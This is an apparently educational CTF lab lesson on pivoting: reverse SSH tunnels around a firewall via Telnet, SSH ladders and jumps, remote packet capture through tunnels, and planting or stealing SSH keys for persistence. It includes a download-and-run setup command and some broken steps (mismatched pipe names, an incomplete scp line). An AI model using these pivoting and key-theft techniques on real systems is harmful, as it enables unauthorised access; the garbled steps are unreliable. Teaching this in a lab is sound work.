---
layout: move
title: Portalord
---

<p><strong>MOVE edition.</strong> <a href="{{ '/workrole/portalord/Portalord' | relative_url }}">Open the original lesson</a>.</p>

# Portalord

# Part 1 · Reverse SSH through a blocked port

<section class="move-card" aria-label="Part 1 MOVE">
<dl>
<dt><span>M</span> Mission</dt><dd>SSH into Ubuntu when its firewall blocks direct access to port 22.</dd>
<dt><span>O</span> Objective</dt><dd>Enter through Telnet, establish a reverse SSH tunnel, and sign in as the Ubuntu user.</dd>
<dt><span>V</span> Validation</dt><dd>Reach the Ubuntu SSH session through <code>ssh -p 2222 ubuntu@localhost</code> and find the flag.</dd>
<dt><span>E</span> Explain / Expand / Explore</dt><dd>How does the Telnet entry point let the reverse SSH tunnel reach a port blocked from outside?</dd>
</dl>
</section>

### Required tools and practice files

Use the Telnet client and SSH on Kali. The Ubuntu setup uses UFW, OpenSSH, telnetd, and openbsd-inetd. Download the practice setup script on Ubuntu:

```bash
curl -sSL https://raw.githubusercontent.com/jboyce1/ppsCTF/main/workrole/portalord/challenges/telnet_only_restricted_user_gen.py -o teluser_setup.py
```

Install the Telnet client on Kali:

```bash
sudo apt install inetutils-telnet
```

<details class="move-help" markdown="1">
<summary>Part 1 walkthrough</summary>

# Portalord    

**Focus**: Multi-plexing and tunneling

**Skill**: Reverse ssh, key-exchange, localhost chaining

**Activity**: Develop pathways to machines inaccesible from your host machine  

<div style="text-align: center;">
  <img src="{{ 'workrole/portalord/images/portalord_banner_v2.png' | relative_url }}" alt="Portalord Logo" style="max-width: 80%; height: auto;">
</div>

---
# Part 1: Reverse ssh by binding highport to blocked port
Use remote ssh to connect back to a localhost and get around ufw rules set up in the environment. This is helpful when firewall rules do not allow access to port 22 from the outside.


### On the ssh-closed-box (ubuntu)
Set this up with the script for practice
<div class="terminal">
curl -sSL https://raw.githubusercontent.com/jboyce1/ppsCTF/main/workrole/portalord/challenges/telnet_only_restricted_user_gen.py -o teluser_setup.py && sudo python3 teluser_setup.py
</div> 

Or set it up manually. You'll learn more but it takes more time:

Set up the ufw (Uncomplicate FireWall) firewalls to block all traffic to port 22
<div class="terminal">
sudo ufw deny 22
sudo ufw allow 23
sudo ufw enable
</div> 

Turn password authentication on for the ssh-closed-box.
<div class="terminal">
sudo sed -i 's/^#\?PasswordAuthentication .*/PasswordAuthentication yes/' /etc/ssh/sshd_config && sudo systemctl restart ssh
</div> 

Create a file that is only accessable to an ssh session by setting a "read only by owner" 
<div class="terminal">
echo "insert a flag here" > /home/ubuntu/ssh_flag.txt
chmod 600 /home/ubuntu/ssh_flag.txt
</div> 

chmod permissions: Read (r=4), Write (w=2), Execute (x=1)

- first int is the owner

- second int is the group

- third int is others

so 600 = 4+2 for the owner and 0 for group and 0 for everyone else

Create a user that can only access telnet specific files
<div class="terminal">
sudo adduser teluser
</div>  

- select a simple password (123)

set limited permissions for teluser

<div class="terminal">
sudo nano /usr/local/bin/telnet_shell.sh
</div>  
Put the following restrictions on the telnet users /bin/bash:
<div class="terminal">
#!/bin/bash
echo "You have limited access."
echo "You may only use: ls, cat"
export PATH=/usr/bin
exec /bin/bash --restricted
</div> 

install and open telnet services
<div class="terminal">
sudo apt update && sudo apt install telnetd -y && sudo apt install openbsd-inetd -y
</div> 

## On the attacker-box
Install telnet if needed:
<div class="terminal">
sudo apt update
</div>
<div class="terminal">
sudo apt install telnet -y
</div>
<div class="terminal">
sudo apt install inetutils-telnet
</div>
<div class="terminal">
command -v telnet
</div>   

Turn on your ability to reverse ssh with a password:
<div class="terminal">
sudo sed -i 's/^#\?PasswordAuthentication .*/PasswordAuthentication yes/' /etc/ssh/sshd_config && sudo systemctl restart ssh
</div>  

Now telnet into the ssh-closed-box
<div class="terminal">
telnet x.x.x.x
</div>  
Now bind a local high port to local 22:
<div class="terminal">
ssh -N -R 2222:localhost:22 kali@your.kali.ip.addr.
</div>  
-N means --no-shell, -R means:--remote-port-forward

If it appears to "hang" you have an open connection

Now from a differnt terminal on you kali localhost
<div class="terminal">
ssh -p 2222 ubuntu@localhost
</div>  
What you are doing is connecting to your local port 2222, which has an open ssh session from the remote device. You are using that port 2222 to ssh to port 22 on the remote device which is only blocked at the firewall and not on the local machine. 

go and find your flag

<div style="text-align: center;">
  <img src="{{ 'workrole/portalord/images/Telnet_and_reverse_SSH.png' | relative_url }}" alt="Portalord Logo" style="max-width: 80%; height: auto;">
</div>



</details>

# Part 2 · Localhost ladders and jumps

<section class="move-card" aria-label="Part 2 MOVE">
<dl>
<dt><span>M</span> Mission</dt><dd>Reach an Ubuntu box that blocks direct access from Kali.</dd>
<dt><span>O</span> Objective</dt><dd>Use the allowed Ubuntu box as a path to the blocked box with a localhost ladder or SSH jump.</dd>
<dt><span>V</span> Validation</dt><dd>Show an SSH session on the blocked box through local port 2224 or the jump connection.</dd>
<dt><span>E</span> Explain / Expand / Explore</dt><dd>How does the allowed box carry the connection to the blocked box?</dd>
</dl>
</section>

### Required tools and practice files

Use SSH on Kali and OpenSSH and UFW on the two Ubuntu boxes.

<details class="move-help" markdown="1">
<summary>Part 2 walkthrough</summary>
# Part 2: Localhost ladders and Jumps

In this situation, you are going to access a box that is only accessible from another box. Setting up portbinding from localhost to allows you to create tunnels. This could be due to your ip being specifically banned, the protocols you need to use are blocked, or the box you are on is just a 'jumpbox' into another network that you do not have access to. The Jump option is fast and the Ladder option is more versitile... pick your poison. 

Step 1: Set up the environment that you will be laddering (at least two, so you will need a partner on the cyber.org range)

ubuntu 1: deny from attack box ip
<div class="terminal">
sudo ufw default allow incoming
sudo ufw deny from kali.1.ip.addr to any
sudo ufw deny from kali.2.ip.addr to any
sudo ufw enable
sudo sed -i 's/^#\?PasswordAuthentication .*/PasswordAuthentication yes/' /etc/ssh/sshd_config && sudo systemctl restart ssh
</div>

ubuntu 2: allow from attack box ip
<div class="terminal">
sudo sed -i 's/^#\?PasswordAuthentication .*/PasswordAuthentication yes/' /etc/ssh/sshd_config && sudo systemctl restart ssh
</div>  

kali 1: ladder method
<div class="terminal">
ssh -N -L 2223:localhost:22 ubuntu@al.lo.w.ip
</div>
- this ties your local loopback ip address port 2223 to your ubuntu@allowip port 22
- test the first step of the "ladder" with ssh -p 2223 ubuntu@localhost
<div class="terminal">
ssh -N -p 2223 -L 2224:de.ny.ip.addr:22 ubuntu@localhost
</div>
this window will hang- that is success.

open a new terminal
<div class="terminal">
ssh -p 2224 ubuntu@localhost
</div> 

kali 2: jump method
<div class="terminal">
ssh -J ubuntu@allowedIP ubuntu@blockedIP
</div>
<div class="terminal">
scp -J ubuntu@allowedIP ubuntu@blockedIP:/directory/file.txt /directory/to/local
</div> 

This is great for a single jump, but does not chain back, cannot be combined with reverse ssh tunnels and cannot use proxychains

<div style="text-align: center;">
  <img src="{{ 'workrole/portalord/images/locahost_ladders_and_jumps.png' | relative_url }}" alt="Portalord Logo" style="max-width: 80%; height: auto;">
</div>



</details>

# Part 3 · Remote Wireshark capture through a ladder

<section class="move-card" aria-label="Part 3 MOVE">
<dl>
<dt><span>M</span> Mission</dt><dd>Observe traffic on an Ubuntu box that Kali cannot reach directly.</dd>
<dt><span>O</span> Objective</dt><dd>Build the ladder tunnel and use a remote tcpdump capture with Wireshark on Kali.</dd>
<dt><span>V</span> Validation</dt><dd>Show the remote Ubuntu traffic appearing in Wireshark on Kali.</dd>
<dt><span>E</span> Explain / Expand / Explore</dt><dd>How does the capture travel from the remote box to Wireshark?</dd>
</dl>
</section>

### Required tools and practice files

Use Wireshark and SSH on Kali and tcpdump and OpenSSH on the remote Ubuntu box. If tcpdump is needed on Ubuntu, install it with:

```bash
sudo apt install tcpdump
```

<details class="move-help" markdown="1">
<summary>Part 3 walkthrough</summary>
# Part 3: Remote wireshark capture through a ladder tunnel
Combining mkfifo wireshark capture to remote capture from chain we will be able to monitor traffic on a device that we do not have direct access to.


Ubuntu 1: deny from attack box IP
<div class="terminal">
sudo ufw default allow incoming
sudo ufw deny from kali.1.ip.addr to any
sudo ufw deny from kali.2.ip.addr to any
sudo ufw enable
sudo sed -i 's/^#\?PasswordAuthentication .*/PasswordAuthentication yes/' /etc/ssh/sshd_config && sudo systemctl restart ssh
</div>

Ubuntu 2: allow from attack box IP
<div class="terminal">
sudo sed -i 's/^#\?PasswordAuthentication .*/PasswordAuthentication yes/' /etc/ssh/sshd_config && sudo systemctl restart ssh
</div>

Kali 1: attack box
<div class="terminal">
Step 1) make your fifo pipe and remote capture
mkdir -p ~/Desktop/rc/
mkfifo ~/Desktop/rc/capture_pipe
</div>

Step 2) Starting Wireshark with -k and -i options
<div class="terminal">
sudo wireshark -k -i ~/Desktop/rc/tunnel_capture
</div>

Step 3) Make a ladder to your remote capture tunnel
<div class="terminal">
ssh -N -L 3301:localhost:22 ubuntu@al.lo.w.ip
</div>  
- for the the local port you pick does not matter, I try to keep them organized in a way I can remember (i.e. 33301 is the first box 33302 is the second... etc)
- it's good to always test your jumps by attempting to ssh -p xxxx user@localhost for each step.

Next make your ladder 'jump'
<div class="terminal">
ssh -N -p 3301 -L 3302:de.ny.ip.addr:22 ubuntu@localhost
</div> 

ssh -p 3302 ubuntu@localhost “sudo tcpdump -s 0 -U -n -w - -i ens5 not port 22” > ~/Desktop/rc/capture_pipe

from your kali, ping the ip address to see if you are indeed capturing the its local traffic.


</details>

# Part 4 · SSH key trust

<section class="move-card" aria-label="Part 4 MOVE">
<dl>
<dt><span>M</span> Mission</dt><dd>Access Ubuntu 2 through a trusted SSH key after password authentication is turned off.</dd>
<dt><span>O</span> Objective</dt><dd>Create a key on Ubuntu 1, share its public key with Ubuntu 2, and explore adding Kali’s public key.</dd>
<dt><span>V</span> Validation</dt><dd>Show that Ubuntu 1 can still connect to Ubuntu 2 with its key after password authentication is disabled.</dd>
<dt><span>E</span> Explain / Expand / Explore</dt><dd>Which public keys in Ubuntu 2’s authorized_keys file allow their matching private keys to sign in?</dd>
</dl>
</section>

### Required tools and practice files

Use ssh-keygen and ssh-copy-id on Ubuntu 1, and SSH on Kali and Ubuntu 2.

<details class="move-help" markdown="1">
<summary>Part 4 walkthrough</summary>
# Part 4a: Exploiting trusted relationships with ssh-keygen

Using an ssh-keygen to allow for access to device  

Ubuntu 2: this is the target device
We need to temporatily enable ssh password auth so we can transfer the access key
<div class="terminal">
sudo sed -i 's/^#\?PasswordAuthentication .*/PasswordAuthentication yes/' /etc/ssh/sshd_config && sudo systemctl restart ssh
</div>

Ubuntu 1: this is the pivot device that will have access via ssh-key
<div class="terminal">
sudo sed -i 's/^#\?PasswordAuthentication .*/PasswordAuthentication yes/' /etc/ssh/sshd_config && sudo systemctl restart ssh
</div>
- this will stay on so we can move into this device

<div class="terminal">
ssh-keygen -b 4096
</div>
- this default saves to the /home/ubuntu/.ssh/id_rsa press enter
- leave the passphrase blank for now by pressing enter

Check to see that the keys were created
<div class="terminal">
ls ~/.ssh/
</div>
- you should see authorized_keys, id_rsa (your private key), and id_rsa.pub (your public key)

Share your key with the target Ubuntu 2
<div class="terminal">
ssh-copy-id -i ~/.ssh/id_rsa.pub ubuntu@ubuntu2ip
</div> 

Ubuntu 2: now turn off password authentication
<div class="terminal">
sudo sed -i 's/^#\?PasswordAuthentication .*/PasswordAuthentication no/' /etc/ssh/sshd_config && sudo systemctl restart ssh
</div>

Kali 1: 
pivot
ssh into Ubuntu 1 and then ssh into Ubuntu 2

copy the key
ssh into Ubuntu 1 and scp the rsa_id from ~/.ssh/ into your local kali 
cd ~/
scp ubuntu@ubuntu1ip:~/.ssh

turn on the scp 

now be sure that you can access the ubuntu@passauthno from ubuntu@passauthyes


<div style="text-align: center;">
<iframe width="560" height="315" src="https://www.youtube.com/embed/vTfQjZIX1vw?si=WgX79sN9Av1Wstrk" title="YouTube video player" frameborder="0" allow="accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; web-share" referrerpolicy="strict-origin-when-cross-origin" allowfullscreen></iframe>
</div>

url to video above: https://youtu.be/vTfQjZIX1vw

# Part 4b: Putting a public key on a target box
Once you are inside of a box you can put your rsa_id.pub into the authorized_keys file. You can either do this using the ssh-copy-id command, as we did in part 4a or by echoing your command into their authorized_keys file. In this video we will also remove a users ssh access by deleting part of their key in the authorized_keys file. 


Kali: check which public key was generated

<div class="terminal">
ls ~/.ssh/*.pub
</div>

- the video uses `id_ed25519.pub`
- the `.pub` file is the public key. The matching `id_ed25519` file is the private key and stays on Kali.

Ubuntu 2: check which keys can log in as `ubuntu`

<div class="terminal">
ssh-keygen -lf ~/.ssh/authorized_keys
</div>

- after the Kali public key is added, you should see its fingerprint alongside the original key from Ubuntu 1
- each valid entry lets the holder of the matching private key log in as this user

Test both connections in fresh terminals

- after the Kali key is added, Kali can log in directly to Ubuntu 2 using its own key
- after the Ubuntu 1 entry is damaged in the demo, Ubuntu 1 can no longer log in using that key. Kali still can.
- when revoking a compromised key, remove its entire entry and test that the keys you intended to keep still work

  
<div style="text-align: center;">
<iframe width="560" height="315" src="https://www.youtube.com/embed/Ip_7YqQa4BU?si=ZGNzYY9iyA7--_iI" title="YouTube video player" frameborder="0" allow="accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; web-share" referrerpolicy="strict-origin-when-cross-origin" allowfullscreen></iframe>
</div>

url to video above: https://youtu.be/Ip_7YqQa4BU


7. using proxychains4 to use local tools on remote networks.

</details>
